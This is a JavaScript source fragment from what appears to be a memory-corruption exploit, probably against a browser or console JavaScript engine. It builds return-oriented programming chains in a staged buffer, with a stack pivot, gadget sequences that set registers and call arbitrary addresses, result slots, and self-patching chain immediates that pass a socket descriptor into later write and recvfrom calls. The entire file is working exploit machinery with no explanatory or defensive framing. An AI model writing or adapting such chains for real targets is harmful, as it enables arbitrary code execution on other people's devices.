//#region Constants
const ROP_H = 0x4000;
const ROP_LIMIT = ROP_H + 0x1800;
const PIVOT_BUF = 0x380;
const PIVOT_BUF_ARG = 0x388;
const CHAIN_SENTINEL_LO = 0xdeadbeef;
const CHAIN_SENTINEL_HI = 0xdeadbeef;
//#endregion

//#region Chain
function mount_pivot(stage, targets, c1, cursor) {
  if (ROP_H + cursor > ROP_LIMIT) throw new Error('ROP_TOO_LONG|' + cursor);

  stage_write64(stage_view, PIVOT_BUF, targets.pop_rsp);
  stage_write64(stage_view, PIVOT_BUF_ARG, stage.backing + ROP_H);
  stage_write64(stage_view, STAGE_K + 8, stage.backing + PIVOT_BUF);
  stage_write64(stage_view, STAGE_K + 16, targets.pivot_target);
}

function build_call_sequence(stage, targets, calls, c1, results) {
  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];

  // fd forwarding: a call tagged {socket:true} stores its return value (rax) into
  // the arg0 (rdi) immediate of every later call tagged {fd:true}, so the fd that
  // socket() returns at run time flows into write()/recvfrom(). There is no
  // memory->register load gadget, so the chain patches its own immediates in place
  // before those calls are reached. Needs a layout pass to know the immediates'
  // offsets up front.
  const dependents = [];
  for (let i = 0; i < calls.length; i++) if (calls[i] && calls[i].fd) dependents.push(i);

  const words_per_call = (call) => {
    let n = 2 + regs.length * 2 + 1; // pop_rax pair + reg pairs + address
    if (results) n += 3; // result store: pop_rdi pair + store_rax
    if (call && call.socket) n += 3 * dependents.length; // one fd store per dependent
    if (call && Array.isArray(call.store_abs)) n += 3 * call.store_abs.length; // store rax to each absolute slot
    return n;
  };
  const starts = new Array(calls.length);
  let acc = 0;
  for (let i = 0; i < calls.length; i++) {
    starts[i] = acc;
    acc += words_per_call(calls[i]) * 8;
  }
  // arg0 immediate of a call = word index 3 (pop_rax,imm,pop_rdi,[imm]).
  const fd_imm_offset = (index) => starts[index] + 3 * 8;

  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };

  for (let index = 0; index < calls.length; index++) {
    const call = calls[index];
    emit_pair(targets.pop_rax, to_bigint(call.rax === undefined ? 0 : call.rax));
    for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(call.args && call.args[i] !== undefined ? call.args[i] : 0));
    emit(to_bigint(call.address));
    if (results) {
      emit_pair(targets.pop_rdi, stage.backing + results + index * 8);
      emit(targets.store_rax);
    }
    if (call && call.socket) {
      for (const dep of dependents) {
        emit_pair(targets.pop_rdi, stage.backing + ROP_H + fd_imm_offset(dep));
        emit(targets.store_rax);
      }
    }
    // store this call's rax (e.g. a forwarded fd) into caller-named absolute
    // addresses, e.g. the rdi-immediate slots of a child thread's ROP chain that
    // the standard {fd:true} forwarding (main-chain only) cannot reach.
    if (call && Array.isArray(call.store_abs)) {
      for (const addr of call.store_abs) {
        emit_pair(targets.pop_rdi, to_bigint(addr));
        emit(targets.store_rax);
      }
    }
  }

  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}

function build_call_chain(stage, targets, address, args, c1, slot, rax, restore = 0) {
  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };

  emit_pair(targets.pop_rax, to_bigint(rax ?? 0));

  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];
  for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(args[i] ?? 0));

  emit(to_bigint(address));
  emit_pair(targets.pop_rdi, stage.backing + slot);
  emit(targets.store_rax);
  if (restore) {
    emit_pair(targets.pop_rax, to_bigint(restore.value));
    emit_pair(targets.pop_rdi, to_bigint(restore.slot));
    emit(targets.store_rax);
  }
  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}
//#endregion

//#region Result slot
function seed_result(offset) {
  stage_write32(stage_view, offset, CHAIN_SENTINEL_LO);
  stage_write32(stage_view, offset + 4, CHAIN_SENTINEL_HI);
}

function result_is_seeded(offset) {
  return stage_view.getUint32(offset, true) === CHAIN_SENTINEL_LO && stage_view.getUint32(offset + 4, true) === CHAIN_SENTINEL_HI;
}
//#endregion
